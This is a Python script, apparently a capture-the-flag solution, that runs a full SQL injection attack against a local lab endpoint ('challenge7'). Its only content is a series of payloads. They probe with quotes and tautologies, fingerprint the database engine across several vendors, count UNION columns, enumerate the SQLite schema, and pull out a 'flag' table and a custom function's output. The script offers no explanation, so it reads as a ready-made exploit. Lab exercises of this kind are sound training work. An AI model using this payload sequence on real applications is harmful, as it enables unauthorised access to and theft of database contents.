#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the SQL injection exploit for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from urllib.request import urlopen
from urllib.parse import quote

urlopen("http://localhost:8080/challenge7", data=b'name=alice').read()
urlopen("http://localhost:8080/challenge7", data=b'name=' + quote("'").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("'").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' or 1=1 ; --").encode()).read()

urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' or conv('a',16,2)=conv('a',16,2) ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' or @@CONNECTIONS>0 ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' or ROWNUM=ROWNUM ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' or 5::int=5 ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' or sqlite_version()=sqlite_version() ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' or val(cvar(1))=1 ; --").encode()).read()

urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT 1 ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT 1, 1 ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT 1, 1, 1 ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT 1, 1, 1, 1 ; --").encode()).read()

urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT sql, 1, 1, 1 FROM sqlite_schema ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT sql, 1, 1, 1 FROM sqlite_master ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT tbl_name, 1, 1, 1 FROM sqlite_master WHERE type='table' ; --").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT name, 1, 1, 1 FROM PRAGMA_TABLE_INFO('flag') ; --").encode()).read()

urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT flag, 1, 1, 1 FROM flag ; --").encode()).read()

urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT name, type, narg, flags FROM pragma_function_list WHERE builtin = 0 ; --").encode()).read()

urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' UNION SELECT flag(), 1, 1, 1 ; --").encode()).read()
